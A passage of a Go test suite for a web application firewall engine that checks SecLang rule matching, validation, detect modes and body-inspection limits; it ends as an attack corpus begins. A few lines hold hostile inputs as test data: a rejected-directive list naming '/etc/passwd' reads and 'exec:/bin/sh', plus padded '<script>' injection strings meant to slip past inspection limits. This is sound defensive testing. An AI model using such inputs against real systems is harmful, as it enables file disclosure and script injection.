		// Chained header rule (User-Agent + X-Forwarded-Host) with lowercase transform
		`SecRule REQUEST_HEADERS:User-Agent "@contains exploitbot" "id:10010,phase:1,deny,status:403,t:none,t:lowercase,chain"`,
		`SecRule REQUEST_HEADERS:X-Forwarded-Host "@streq evil.example" "t:none,t:lowercase"`,
		// Cookie selector
		`SecRule REQUEST_COOKIES:role "@streq superadmin" "id:10011,phase:1,deny,status:403,t:none"`,
		// Method selector
		`SecRule REQUEST_METHOD "@streq TRACE" "id:10012,phase:1,deny,status:403,t:none"`,
		// Query ARGS with htmlEntityDecode transform
		`SecRule ARGS:q "@contains <img" "id:10013,phase:2,deny,status:403,t:none,t:htmlEntityDecode,t:lowercase"`,
		// JSON body selector
		`SecRule ARGS:json.role "@streq root" "id:10014,phase:2,deny,status:403,t:none"`,
		// XML body selector
		`SecRule XML:/* "@contains forbidden-xml" "id:10015,phase:2,deny,status:403,t:none"`,
		// Rule that can be disabled on /api/notes via ctl:ruleRemoveById
		`SecRule REQUEST_URI "@beginsWith /api/notes" "id:10001,phase:1,pass,nolog,ctl:ruleRemoveById=941100"`,
		`SecRule ARGS:json.note "@contains trigger-941100" "id:941100,phase:2,deny,status:403,t:none"`,
		// Non-disruptive pass+log rule
		`SecRule REQUEST_HEADERS:X-Audit-Tag "@streq watch" "id:10020,phase:1,pass,log,t:none"`,
	}
	rawPolicy, err := json.Marshal(map[string]any{
		"waf":          "block",
		"secLangRules": secRules,
	})
	if err != nil {
		t.Fatal(err)
	}

	cases := []struct {
		name       string
		method     string
		target     string
		route      string
		media      string
		body       string
		headers    http.Header
		wantAllow  bool
		wantStatus int
		wantMatch  string
		wantAction string
	}{
		{
			name:       "chained headers match both",
			method:     "GET",
			target:     "/app",
			route:      "app",
			headers:    http.Header{"User-Agent": {"ExploitBot/1.0"}, "X-Forwarded-Host": {"EVIL.EXAMPLE"}},
			wantAllow:  false,
			wantStatus: 403,
			wantMatch:  "10010",
			wantAction: "deny",
		},
		{
			name:       "chained headers partial does not match",
			method:     "GET",
			target:     "/app",
			route:      "app",
			headers:    http.Header{"User-Agent": {"ExploitBot/1.0"}, "X-Forwarded-Host": {"safe.example"}},
			wantAllow:  true,
			wantStatus: 200,
		},
		{
			name:       "cookie match",
			method:     "GET",
			target:     "/app",
			route:      "app",
			headers:    http.Header{"Cookie": {"role=superadmin; theme=dark"}},
			wantAllow:  false,
			wantStatus: 403,
			wantMatch:  "10011",
			wantAction: "deny",
		},
		{
			name:       "method match",
			method:     "TRACE",
			target:     "/app",
			route:      "app",
			wantAllow:  false,
			wantStatus: 403,
			wantMatch:  "10012",
			wantAction: "deny",
		},
		{
			name:       "args htmlEntityDecode transform",
			method:     "GET",
			target:     "/search?q=%26lt%3BIMG",
			route:      "search",
			wantAllow:  false,
			wantStatus: 403,
			wantMatch:  "10013",
			wantAction: "deny",
		},
		{
			name:       "json body field match",
			method:     "POST",
			target:     "/api/users",
			route:      "api/users",
			media:      "application/json",
			body:       `{"role":"root","secret":"do-not-leak"}`,
			wantAllow:  false,
			wantStatus: 403,
			wantMatch:  "10014",
			wantAction: "deny",
		},
		{
			name:       "xml body match",
			method:     "POST",
			target:     "/api/xml",
			route:      "api/xml",
			media:      "application/xml",
			body:       `<note><text>forbidden-xml</text><secret>do-not-leak</secret></note>`,
			wantAllow:  false,
			wantStatus: 403,
			wantMatch:  "10015",
			wantAction: "deny",
		},
		{
			name:       "ctl ruleRemoveById allows /api/notes",
			method:     "POST",
			target:     "/api/notes",
			route:      "api/notes",
			media:      "application/json",
			body:       `{"note":"trigger-941100"}`,
			wantAllow:  true,
			wantStatus: 200,
		},
		{
			name:       "rule 941100 still blocks /api/other",
			method:     "POST",
			target:     "/api/other",
			route:      "api/other",
			media:      "application/json",
			body:       `{"note":"trigger-941100"}`,
			wantAllow:  false,
			wantStatus: 403,
			wantMatch:  "941100",
			wantAction: "deny",
		},
		{
			name:       "pass log rule records match without blocking",
			method:     "GET",
			target:     "/app",
			route:      "app",
			headers:    http.Header{"X-Audit-Tag": {"watch"}},
			wantAllow:  true,
			wantStatus: 200,
			wantMatch:  "10020",
			wantAction: "log",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			e := &Engine{layers: map[string]string{"*": string(rawPolicy)}, cache: map[string]*policy{}}
			var bodyReader io.Reader
			if tc.body != "" {
				bodyReader = strings.NewReader(tc.body)
			}
			r := httptest.NewRequest(tc.method, tc.target, bodyReader)
			if tc.media != "" {
				r.Header.Set("Content-Type", tc.media)
			}
			for k, vals := range tc.headers {
				for _, v := range vals {
					r.Header.Add(k, v)
				}
			}
			w := httptest.NewRecorder()
			allowed := allowedRequest(e, w, r, "lab", "site", tc.route)
			if allowed != tc.wantAllow || w.Code != tc.wantStatus {
				t.Fatalf("got allowed=%v status=%d, want allowed=%v status=%d", allowed, w.Code, tc.wantAllow, tc.wantStatus)
			}
			if tc.body != "" {
				replayed, err := io.ReadAll(r.Body)
				if err != nil || string(replayed) != tc.body {
					t.Fatalf("body replay mismatch: got %q want %q", string(replayed), tc.body)
				}
			}
			view := e.Events(state.Identity{Global: true}, "")
			if len(view.Events) != 1 {
				t.Fatalf("expected 1 event, got %d", len(view.Events))
			}
			ev := view.Events[0]
			if tc.wantMatch != "" {
				found := false
				for _, m := range ev.Matches {
					if m.ID == tc.wantMatch && m.Action == tc.wantAction {
						found = true
					}
				}
				if !found {
					t.Fatalf("expected match id=%s action=%s, got %+v", tc.wantMatch, tc.wantAction, ev.Matches)
				}
			}
			encoded, _ := json.Marshal(view)
			for _, sensitive := range []string{"do-not-leak", "superadmin", "ExploitBot", "EVIL.EXAMPLE", "forbidden-xml"} {
				if strings.Contains(string(encoded), sensitive) {
					t.Fatalf("event leaked sensitive value %q: %s", sensitive, string(encoded))
				}
			}
		})
	}
}

func TestSecLangValidationAndAllowlist(t *testing.T) {
	// 64 valid directives should compile.
	valid64 := make([]string, 64)
	for i := range valid64 {
		valid64[i] = `SecRule REQUEST_HEADERS:X-Test "@streq match" "id:` + strings.TrimSpace(strconv.Itoa(20000+i)) + `,phase:1,pass,log,t:none"`
	}
	raw64, _ := json.Marshal(map[string]any{"secLangRules": valid64})
	if _, _, err := merge(defaults(), "*", string(raw64)); err != nil {
		t.Fatalf("64 valid directives rejected: %v", err)
	}

	// 65 directives must be rejected.
	invalid65 := append(append([]string(nil), valid64...), `SecRule REQUEST_HEADERS:X-Test "@streq match" "id:20999,phase:1,pass,log,t:none"`)
	raw65, _ := json.Marshal(map[string]any{"secLangRules": invalid65})
	if _, _, err := merge(defaults(), "*", string(raw65)); err == nil || !errors.Is(err, ErrPolicy) {
		t.Fatalf("65 directives accepted: %v", err)
	}

	// SecRuleRemoveById and SecRuleUpdateTargetById are allowed.
	allowedDirectives, _ := json.Marshal(map[string]any{
		"secLangRules": []string{
			`SecRule REQUEST_HEADERS:X-Test "@streq a" "id:30001,phase:1,deny,t:none"`,
			`SecRuleUpdateTargetById 30001 "!REQUEST_HEADERS:X-Ignore"`,
			`SecRuleRemoveById 30001`,
		},
	})
	if _, _, err := merge(defaults(), "*", string(allowedDirectives)); err != nil {
		t.Fatalf("allowlisted directives rejected: %v", err)
	}

	// Forbidden directives, operators, actions, and syntax errors must be rejected.
	forbidden := []string{
		`Include /etc/passwd`,
		`SecRuleEngine On`,
		`SecAuditLog /tmp/audit.log`,
		`SecDataDir /tmp`,
		`SecAction "id:30010,phase:1,pass"`,
		`SecRule REQUEST_URI "@inspectFile /bin/true" "id:30011,phase:1,deny"`,
		`SecRule REQUEST_URI "@pmFromFile /etc/hosts" "id:30012,phase:1,deny"`,
		`SecRule REQUEST_URI "@ipMatchFromFile /etc/hosts" "id:30013,phase:1,deny"`,
		`SecRule REQUEST_URI "@streq /a" "id:30014,phase:1,pass,ctl:ruleEngine=On"`,
		`SecRule REQUEST_URI "@streq /a" "id:30015,phase:1,pass,ctl:auditEngine=On"`,
		`SecRule REQUEST_URI "@streq /a" "id:30016,phase:1,pass,exec:/bin/sh"`,
		`SecRule REQUEST_URI "@rx [" "id:30017,phase:1,deny"`,
		`SecRule INVALID_SYNTAX`,
		``,
	}
	for _, dir := range forbidden {
		payload, _ := json.Marshal(map[string]any{"secLangRules": []string{dir}})
		if _, _, err := merge(defaults(), "*", string(payload)); err == nil || !errors.Is(err, ErrPolicy) {
			t.Fatalf("forbidden/invalid directive %q was accepted: err=%v", dir, err)
		}
	}
}

func TestSecLangDetectModeIsolationAndNoBans(t *testing.T) {
	db, err := state.Open(filepath.Join(t.TempDir(), "state"), "")
	if err != nil {
		t.Fatal(err)
	}
	defer db.Close()
	if _, err = db.CreateEnvironment("owner", "lab", "Lab"); err != nil {
		t.Fatal(err)
	}
	if err = db.ConfigureApp("owner", "lab", "site", state.Config{Kind: "static"}, true); err != nil {
		t.Fatal(err)
	}
	detectPolicy, _ := json.Marshal(map[string]any{
		"waf":          "detect",
		"banAfter":     1,
		"secLangRules": []string{`SecRule REQUEST_HEADERS:X-Exploit "@streq 1" "id:40001,phase:1,deny,status:403,t:none"`},
	})
	if err = db.SavePolicy("owner", "lab", string(detectPolicy)); err != nil {
		t.Fatal(err)
	}
	e, err := New(db)
	if err != nil {
		t.Fatal(err)
	}
	for range 3 {
		r := httptest.NewRequest("GET", "/test", nil)
		r.RemoteAddr = "192.0.2.99:1234"
		r.Header.Set("X-Exploit", "1")
		w := httptest.NewRecorder()
		if !allowedRequest(e, w, r, "lab", "site", "test") || w.Code != 200 {
			t.Fatalf("detect mode blocked request: status=%d", w.Code)
		}
	}
	if active, _ := e.SecuritySignals(time.Now()); len(active) != 0 {
		t.Fatalf("detect mode issued bans: %+v", active)
	}
	view := e.Events(state.Identity{Global: true}, "")
	if len(view.Events) != 3 || view.Events[0].Action != "detected" {
		t.Fatalf("expected detected events in detect mode, got %+v", view.Events)
	}
}

func TestSecLangPreviewWeakerAndCorruptRecovery(t *testing.T) {
	db, err := state.Open(filepath.Join(t.TempDir(), "state"), "")
	if err != nil {
		t.Fatal(err)
	}
	defer db.Close()
	if _, err = db.CreateEnvironment("owner", "lab", "Lab"); err != nil {
		t.Fatal(err)
	}
	for _, app := range []string{"one", "two"} {
		if err = db.ConfigureApp("owner", "lab", app, state.Config{Kind: "static"}, true); err != nil {
			t.Fatal(err)
		}
	}
	e, err := New(db)
	if err != nil {
		t.Fatal(err)
	}

	// Inspect and save global block policy with a SecLang rule.
	inspected, err := e.Edit("owner", Input{Action: "inspect"})
	if err != nil {
		t.Fatal(err)
	}
	baseSettings := Patch{
		"waf": json.RawMessage(`"block"`),
		"secLangRules": json.RawMessage(`[
			"SecRule ARGS:json.note \"@contains bad\" \"id:941100,phase:2,deny,status:403,t:none\""
		]`),
	}
	preview, err := e.Edit("owner", Input{
		Action:   "preview",
		Revision: inspected.Revision,
		Settings: baseSettings,
		Sample: &Sample{
			Address: "192.0.2.10",
			Method:  "POST",
			Path:    "/api/notes",
			Headers: map[string]string{"Content-Type": "application/json"},
			Body:    `{"note":"bad"}`,
		},
	})
	if err != nil || preview.Decision != "WAF block" || len(preview.Matches) != 1 || preview.Matches[0].ID != "941100" {
		t.Fatalf("unexpected preview result: view=%+v err=%v", preview, err)
	}
	if _, err = e.Edit("owner", Input{Action: "save", Revision: inspected.Revision, Settings: baseSettings}); err != nil {
		t.Fatal(err)
	}

	// Override on lab/one adding ctl:ruleRemoveById for /api/notes -> preview becomes allowed + weaker warning!
	appInspected, err := e.Edit("owner", Input{Action: "inspect", Environment: "lab", App: "one"})
	if err != nil {
		t.Fatal(err)
	}
	tunedSettings := Patch{
		"secLangRules": json.RawMessage(`[
			"SecRule REQUEST_URI \"@beginsWith /api/notes\" \"id:10001,phase:1,pass,nolog,ctl:ruleRemoveById=941100\"",
			"SecRule ARGS:json.note \"@contains bad\" \"id:941100,phase:2,deny,status:403,t:none\""
		]`),
	}
	tunedPreview, err := e.Edit("owner", Input{
		Action:      "preview",
		Environment: "lab",
		App:         "one",
		Revision:    appInspected.Revision,
		Settings:    tunedSettings,
		Sample: &Sample{
			Address: "192.0.2.10",
			Method:  "POST",
			Path:    "/api/notes",
			Headers: map[string]string{"Content-Type": "application/json"},
			Body:    `{"note":"bad"}`,
		},
	})
	if err != nil || tunedPreview.Decision != "allowed" || tunedPreview.Warning == "" {
		t.Fatalf("expected allowed + weaker warning for tuned preview, got view=%+v err=%v", tunedPreview, err)
	}

	// Corrupt stored SecLang policy must be isolated on startup without affecting sibling app.
	if err = db.SavePolicy("owner", "lab/one", `{"secLangRules":["Include /etc/passwd"]}`); err != nil {
		t.Fatal(err)
	}
	e, err = New(db)
	if err != nil {
		t.Fatalf("startup failed with corrupt SecLang policy: %v", err)
	}
	if !e.lookup("lab", "one").Invalid || e.lookup("lab", "two").Invalid {
		t.Fatalf("corrupt SecLang policy was not isolated")
	}
}

func TestBodyInspectionLimitsAndOverflowGuardrails(t *testing.T) {
	// Validation of bodyInspectBytes and bodyOverflow.
	for _, raw := range []string{
		`{"bodyInspectBytes":512}`,
		`{"bodyInspectBytes":1048577}`,
		`{"bodyOverflow":"invalid"}`,
	} {
		if _, _, err := merge(defaults(), "*", raw); err != ErrPolicy {
			t.Fatalf("expected ErrPolicy for %s, got %v", raw, err)
		}
	}
	if _, _, err := merge(defaults(), "*", `{"bodyInspectBytes":1048576,"bodyOverflow":"block"}`); err != nil {
		t.Fatalf("expected 1 MiB bodyInspectBytes and block overflow to be accepted, got %v", err)
	}

	// weaker() flags lowering bodyInspectBytes and relaxing bodyOverflow.
	base := defaults()
	base.BodyInspectBytes = 262144
	base.BodyOverflow = "block"
	lowerInspect := base
	lowerInspect.BodyInspectBytes = 131072
	if !weaker(base, lowerInspect) {
		t.Fatal("expected lowering bodyInspectBytes to be flagged as weaker")
	}
	higherInspect := base
	higherInspect.BodyInspectBytes = 524288
	if weaker(base, higherInspect) {
		t.Fatal("expected raising bodyInspectBytes not to be flagged as weaker")
	}
	detectOverflow := base
	detectOverflow.BodyOverflow = "detect"
	if !weaker(base, detectOverflow) {
		t.Fatal("expected relaxing bodyOverflow from block to detect to be weaker")
	}
	allowOverflow := defaults()
	allowOverflow.BodyOverflow = "allow"
	if !weaker(defaults(), allowOverflow) {
		t.Fatal("expected relaxing bodyOverflow from detect to allow to be weaker")
	}
	stricterOverflow := defaults()
	stricterOverflow.BodyOverflow = "block"
	if weaker(defaults(), stricterOverflow) {
		t.Fatal("expected tightening bodyOverflow from detect to block not to be weaker")
	}

	// Detect-first overflow, overflow blocking, allow mode, and decompressed overflow (gzip + deflate).
	paddedRaw := strings.Repeat("a", 4096) + "<script>alert(1)</script>"
	paddedGzip := gzipBytes(t, strings.Repeat("b", 8192)+"<script>alert(1)</script>")
	paddedDeflate := zlibBytes(t, strings.Repeat("c", 8192)+"<script>alert(1)</script>")

	cases := []struct {
		name               string
		policyJSON         string
		media              string
		encoding           string
		body               string
		wantAllowed        bool
		wantStatus         int
		wantAction         string
		wantBodyInspection string
		wantMatchID        string
	}{
		{
			name:               "raw overflow detect mode allows and records body-truncated",
			policyJSON:         `{"waf":"block","bodyInspectBytes":4096,"bodyOverflow":"detect","banAfter":1}`,
			media:              "text/plain",
			body:               paddedRaw,
			wantAllowed:        true,
			wantStatus:         200,
			wantAction:         "detected",
			wantBodyInspection: "truncated",
			wantMatchID:        "body-truncated",
		},
		{
			name:               "raw overflow block mode fails closed with 413 when waf is block",
			policyJSON:         `{"waf":"block","bodyInspectBytes":4096,"bodyOverflow":"block","banAfter":1}`,
			media:              "text/plain",
			body:               paddedRaw,
			wantAllowed:        false,
			wantStatus:         413,
			wantAction:         "blocked",
			wantBodyInspection: "truncated",
			wantMatchID:        "body-truncated",
		},
		{
			name:               "raw overflow block mode stays detect-only when waf is detect",
			policyJSON:         `{"waf":"detect","bodyInspectBytes":4096,"bodyOverflow":"block","banAfter":1}`,
			media:              "text/plain",
			body:               paddedRaw,
			wantAllowed:        true,
			wantStatus:         200,
			wantAction:         "detected",
			wantBodyInspection: "truncated",
			wantMatchID:        "body-truncated",
		},
		{
			name:               "raw overflow allow mode records truncated telemetry without detection",
			policyJSON:         `{"waf":"block","bodyInspectBytes":4096,"bodyOverflow":"allow"}`,
			media:              "text/plain",
			body:               paddedRaw,
			wantAllowed:        true,
			wantStatus:         200,
			wantAction:         "allowed",
			wantBodyInspection: "truncated",
		},
		{
			name:               "larger bodyInspectBytes catches attack past 4096 bytes",
			policyJSON:         `{"waf":"block","bodyInspectBytes":16384,"bodyOverflow":"detect"}`,
			media:              "text/plain",
			body:               paddedRaw,
			wantAllowed:        false,
			wantStatus:         403,
			wantAction:         "blocked",
			wantBodyInspection: "inspected",
			wantMatchID:        "script-element",
		},
		{
			name:               "gzip decompressed overflow detect mode",
			policyJSON:         `{"waf":"block","bodyInspectBytes":4096,"bodyOverflow":"detect","banAfter":1}`,
			media:              "text/plain",
			encoding:           "gzip",
			body:               paddedGzip,
			wantAllowed:        true,
			wantStatus:         200,
			wantAction:         "detected",
			wantBodyInspection: "decompressed-overflow",
			wantMatchID:        "decompressed-overflow",
		},
		{
			name:               "gzip decompressed overflow block mode",
			policyJSON:         `{"waf":"block","bodyInspectBytes":4096,"bodyOverflow":"block"}`,
			media:              "text/plain",
			encoding:           "gzip",
			body:               paddedGzip,
			wantAllowed:        false,
			wantStatus:         413,
			wantAction:         "blocked",
			wantBodyInspection: "decompressed-overflow",
			wantMatchID:        "decompressed-overflow",
		},
		{
			name:               "deflate decompressed overflow detect mode",
			policyJSON:         `{"waf":"block","bodyInspectBytes":4096,"bodyOverflow":"detect","banAfter":1}`,
			media:              "text/plain",
			encoding:           "deflate",
			body:               paddedDeflate,
			wantAllowed:        true,
			wantStatus:         200,
			wantAction:         "detected",
			wantBodyInspection: "decompressed-overflow",
			wantMatchID:        "decompressed-overflow",
		},
		{
			name:               "deflate decompressed overflow block mode",
			policyJSON:         `{"waf":"block","bodyInspectBytes":4096,"bodyOverflow":"block"}`,
			media:              "text/plain",
			encoding:           "deflate",
			body:               paddedDeflate,
			wantAllowed:        false,
			wantStatus:         413,
			wantAction:         "blocked",
			wantBodyInspection: "decompressed-overflow",
			wantMatchID:        "decompressed-overflow",
		},
		{
			name:               "missing content-type benign body emits detect-only signal without block or ban",
			policyJSON:         `{"waf":"block","banAfter":1}`,
			media:              "",
			body:               `hello benign body`,
			wantAllowed:        true,
			wantStatus:         200,
			wantAction:         "detected",
			wantBodyInspection: "inspected",
			wantMatchID:        "missing-content-type",
		},
		{
			name:               "malformed content-type benign body emits detect-only signal without block or ban",
			policyJSON:         `{"waf":"block","banAfter":1}`,
			media:              "not/valid; ===",
			body:               `hello benign body`,
			wantAllowed:        true,
			wantStatus:         200,
			wantAction:         "detected",
			wantBodyInspection: "inspected",
			wantMatchID:        "malformed-content-type",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			e := &Engine{layers: map[string]string{"*": tc.policyJSON}, cache: map[string]*policy{}}
			r := httptest.NewRequest("POST", "/submit", strings.NewReader(tc.body))
			r.RemoteAddr = "192.0.2.55:12345"
			if tc.media != "" {
				r.Header.Set("Content-Type", tc.media)
			}
			if tc.encoding != "" {
				r.Header.Set("Content-Encoding", tc.encoding)
			}
			w := httptest.NewRecorder()
			gotAllowed := allowedRequest(e, w, r, "lab", "site", "submit")
			if gotAllowed != tc.wantAllowed || w.Code != tc.wantStatus {
				t.Fatalf("got allowed=%v status=%d, want allowed=%v status=%d", gotAllowed, w.Code, tc.wantAllowed, tc.wantStatus)
			}
			replayed, err := io.ReadAll(r.Body)
			if err != nil || string(replayed) != tc.body {
				t.Fatalf("upstream body replay mismatch: len=%d want=%d err=%v", len(replayed), len(tc.body), err)
			}
			view := e.Events(state.Identity{Global: true}, "")
			if len(view.Events) != 1 {
				t.Fatalf("expected 1 event, got %d", len(view.Events))
			}
			ev := view.Events[0]
			if ev.Action != tc.wantAction || ev.BodyInspection != tc.wantBodyInspection {
				t.Fatalf("unexpected event: action=%s bodyInspection=%s want action=%s bodyInspection=%s", ev.Action, ev.BodyInspection, tc.wantAction, tc.wantBodyInspection)
			}
			if tc.wantMatchID != "" {
				found := false
				for _, m := range ev.Matches {
					if m.ID == tc.wantMatchID {
						found = true
					}
				}
				if !found {
					t.Fatalf("expected match %q in %+v", tc.wantMatchID, ev.Matches)
				}
			}
			if tc.wantAllowed {
				if active, _ := e.SecuritySignals(time.Now()); len(active) != 0 {
					t.Fatalf("detect-only event unexpectedly issued a ban: %+v", active)
				}
			}
		})
	}
}

func TestCorazaNumericRuleIDValidationAndDisabledExclude(t *testing.T) {
	// Valid numeric Coraza rule IDs accepted in wafDisabledRules, exclude, ruleOverrides, wafExceptions.ruleIds.
	validPolicy := `{
		"waf": "block",
		"wafDisabledRules": ["941100", "script-element"],
		"exclude": ["10010:/allowed", "sql-union:/also-allowed"],
		"ruleOverrides": {"10011": "detect", "10012": "off", "active-uri": "challenge"},
		"wafExceptions": [
			{"id": "allow-numeric", "ruleIds": ["10013", "script-element"], "params": ["q"]}
		],
		"secLangRules": [
			"SecRule ARGS:q \"@contains trigger\" \"id:941100,phase:2,deny,status:403,t:none\"",
			"SecRule ARGS:q \"@contains trigger\" \"id:10010,phase:2,deny,status:403,t:none\""
		]
	}`
	if _, _, err := merge(defaults(), "*", validPolicy); err != nil {
		t.Fatalf("expected valid numeric Coraza rule IDs to compile, got %v", err)
	}

	// Invalid numeric IDs (non-positive, leading zero, malformed, overflow, reserved 990090-990099) must be rejected.
	badIDs := []string{"0", "-1", "010010", "10010abc", "9999999999", "990090", "990093", "990099"}
	for _, bad := range badIDs {
		for _, payload := range []map[string]any{
			{"wafDisabledRules": []string{bad}},
			{"exclude": []string{bad + ":/path"}},
			{"ruleOverrides": map[string]string{bad: "detect"}},
			{"wafExceptions": []map[string]any{{"ruleIds": []string{bad}}}},
		} {
			raw, _ := json.Marshal(payload)
			if _, _, err := merge(defaults(), "*", string(raw)); !errors.Is(err, ErrPolicy) {
				t.Fatalf("expected ErrPolicy for %s, got %v", string(raw), err)
			}
		}
	}

	// Preserve strict idPattern for categories, custom RE2 rule names, and exception labels.
	for _, raw := range []string{
		`{"wafCategories":["10010"]}`,
		`{"rules":["10010:5:bad"]}`,
		`{"wafExceptions":[{"id":"10010","paths":["/ok"]}]}`,
	} {
		if _, _, err := merge(defaults(), "*", raw); !errors.Is(err, ErrPolicy) {
			t.Fatalf("expected strict idPattern rejection for %s, got %v", raw, err)
		}
	}

	// Verify wafDisabledRules removes numeric Coraza rule and exclude skips it only on the excluded path.
	e := &Engine{layers: map[string]string{"*": validPolicy}, cache: map[string]*policy{}}
	// On /allowed: 941100 is disabled via SecRuleRemoveById, 10010 is excluded on /allowed -> allowed with score 0.
	rAllowed := httptest.NewRequest("GET", "/allowed?q=trigger", nil)
	rAllowed.RemoteAddr = "192.0.2.10:1234"
	wAllowed := httptest.NewRecorder()
	if !allowedRequest(e, wAllowed, rAllowed, "lab", "site", "allowed") || wAllowed.Code != 200 {
		t.Fatalf("expected disabled/excluded numeric rules to allow /allowed, got status=%d", wAllowed.Code)
	}
	// On /other: 941100 is still disabled, but 10010 blocks.
	rOther := httptest.NewRequest("GET", "/other?q=trigger", nil)
	rOther.RemoteAddr = "192.0.2.10:1234"
	wOther := httptest.NewRecorder()
	if allowedRequest(e, wOther, rOther, "lab", "site", "other") || wOther.Code != 403 {
		t.Fatalf("expected rule 10010 to block /other, got status=%d", wOther.Code)
	}
	events := e.Events(state.Identity{Global: true}, "").Events
	if len(events) != 2 || events[0].Score != 0 || len(events[1].Matches) != 1 || events[1].Matches[0].ID != "10010" {
		t.Fatalf("unexpected events for disabled/excluded numeric rules: %+v", events)
	}
}

func TestCorazaRemoteAddrLiveAndSimulation(t *testing.T) {
	rawPolicy, err := json.Marshal(map[string]any{
		"waf": "block",
		"secLangRules": []string{
			`SecRule REMOTE_ADDR "@ipMatch 198.51.100.0/24" "id:10050,phase:1,deny,status:403,t:none"`,
		},
	})
	if err != nil {
		t.Fatal(err)
	}
	e := &Engine{layers: map[string]string{"*": string(rawPolicy)}, cache: map[string]*policy{}}

	// Live request from matching IP -> blocked by 10050.
	rMatch := httptest.NewRequest("GET", "/app", nil)
	rMatch.RemoteAddr = "198.51.100.42:5555"
	wMatch := httptest.NewRecorder()
	if allowedRequest(e, wMatch, rMatch, "lab", "site", "app") || wMatch.Code != 403 {
		t.Fatalf("expected REMOTE_ADDR rule to block 198.51.100.42, got status=%d", wMatch.Code)
	}
	// Live request from non-matching IP -> allowed.
	rSafe := httptest.NewRequest("GET", "/app", nil)
	rSafe.RemoteAddr = "192.0.2.10:5555"
	wSafe := httptest.NewRecorder()
	if !allowedRequest(e, wSafe, rSafe, "lab", "site", "app") || wSafe.Code != 200 {
		t.Fatalf("expected non-matching REMOTE_ADDR to be allowed, got status=%d", wSafe.Code)
	}

	// Sample simulation from matching IP -> blocked by 10050.
	simMatch, err := e.Simulate(SimulationInput{
		Sample: &Sample{Address: "198.51.100.77", Method: "GET", Path: "/app"},
	})
	if err != nil {
		t.Fatal(err)
	}
	if simMatch.Result.Decision != "WAF block" || len(simMatch.Result.Matches) != 1 || simMatch.Result.Matches[0].ID != "10050" {
		t.Fatalf("expected simulation REMOTE_ADDR block by 10050, got %+v", simMatch.Result)
	}
	// Sample simulation from non-matching IP -> allowed.
	simSafe, err := e.Simulate(SimulationInput{
		Sample: &Sample{Address: "192.0.2.10", Method: "GET", Path: "/app"},
	})
	if err != nil {
		t.Fatal(err)
	}
	if simSafe.Result.Decision != "allowed" || len(simSafe.Result.Matches) != 0 {
		t.Fatalf("expected simulation non-matching REMOTE_ADDR to allow, got %+v", simSafe.Result)
	}
}

func TestCorazaOffModeWithActiveRuleOverridesLiveAndSimulation(t *testing.T) {
	rawPolicy, err := json.Marshal(map[string]any{
		"waf": "off",
		"ruleOverrides": map[string]string{
			"10060": "detect",
			"10061": "block",
		},
		"secLangRules": []string{
			`SecRule ARGS:q "@contains detect-me" "id:10060,phase:2,deny,status:403,t:none"`,
			`SecRule ARGS:q "@contains block-me" "id:10061,phase:2,deny,status:403,t:none"`,
			`SecRule ARGS:q "@contains stay-off" "id:10062,phase:2,deny,status:403,t:none"`,
		},
	})
	if err != nil {
		t.Fatal(err)
	}
	e := &Engine{layers: map[string]string{"*": string(rawPolicy)}, cache: map[string]*policy{}}

	// 1. Overridden to detect: allowed in live traffic and detected in simulation.
	rDetect := httptest.NewRequest("GET", "/app?q=detect-me", nil)
	rDetect.RemoteAddr = "192.0.2.10:1234"
	wDetect := httptest.NewRecorder()
	if !allowedRequest(e, wDetect, rDetect, "lab", "site", "app") || wDetect.Code != 200 {
		t.Fatalf("expected detect override in global off mode to allow, got status=%d", wDetect.Code)
	}
	simDetect, err := e.Simulate(SimulationInput{
		Sample: &Sample{Address: "192.0.2.10", Method: "GET", Path: "/app", Query: "q=detect-me"},
	})
	if err != nil {
		t.Fatal(err)
	}
	if simDetect.Result.Decision != "allowed with WAF detection" || len(simDetect.Result.Matches) != 1 || simDetect.Result.Matches[0].ID != "10060" {
		t.Fatalf("expected simulation detect override match 10060, got %+v", simDetect.Result)
	}

	// 2. Overridden to block: blocked in both live traffic and simulation.
	rBlock := httptest.NewRequest("GET", "/app?q=block-me", nil)
	rBlock.RemoteAddr = "192.0.2.10:1234"
	wBlock := httptest.NewRecorder()
	if allowedRequest(e, wBlock, rBlock, "lab", "site", "app") || wBlock.Code != 403 {
		t.Fatalf("expected block override in global off mode to block, got status=%d", wBlock.Code)
	}
	simBlock, err := e.Simulate(SimulationInput{
		Sample: &Sample{Address: "192.0.2.10", Method: "GET", Path: "/app", Query: "q=block-me"},
	})
	if err != nil {
		t.Fatal(err)
	}
	if simBlock.Result.Decision != "WAF block" || len(simBlock.Result.Matches) != 1 || simBlock.Result.Matches[0].ID != "10061" {
		t.Fatalf("expected simulation block override by 10061, got %+v", simBlock.Result)
	}

	// 3. Non-overridden rule 10062 stays off: allowed with zero matches.
	rOff := httptest.NewRequest("GET", "/app?q=stay-off", nil)
	rOff.RemoteAddr = "192.0.2.10:1234"
	wOff := httptest.NewRecorder()
	if !allowedRequest(e, wOff, rOff, "lab", "site", "app") || wOff.Code != 200 {
		t.Fatalf("expected non-overridden rule in global off mode to allow, got status=%d", wOff.Code)
	}
	events := e.Events(state.Identity{Global: true}, "").Events
	if len(events) != 3 || events[0].Action != "detected" || events[1].Action != "blocked" || events[2].Action != "allowed" || len(events[2].Matches) != 0 {
		t.Fatalf("unexpected events for off-mode overrides: %+v", events)
	}

	// 4. Global WAF off with no active overrides skips Coraza completely.
	offPolicy, _ := json.Marshal(map[string]any{
		"waf": "off",
		"secLangRules": []string{
			`SecRule ARGS:q "@contains block-me" "id:10061,phase:2,deny,status:403,t:none"`,
		},
	})
	eOff := &Engine{layers: map[string]string{"*": string(offPolicy)}, cache: map[string]*policy{}}
	rSkip := httptest.NewRequest("GET", "/app?q=block-me", nil)
	rSkip.RemoteAddr = "192.0.2.10:1234"
	wSkip := httptest.NewRecorder()
	if !allowedRequest(eOff, wSkip, rSkip, "lab", "site", "app") || wSkip.Code != 200 {
		t.Fatalf("expected global off with no overrides to skip Coraza, got status=%d", wSkip.Code)
	}
	if evOff := eOff.Events(state.Identity{Global: true}, "").Events; len(evOff) != 1 || evOff[0].Action != "allowed" || len(evOff[0].Matches) != 0 {
		t.Fatalf("expected no matches when WAF is completely off, got %+v", evOff)
	}
}

func TestWAFDefaultAdmitCorpus(t *testing.T) {
	type sample struct {
		name        string
		method      string
		target      string
		route       string
		media       string
		body        string
		headers     http.Header
		wantRuleIDs []string
	}

	attacks := []sample{
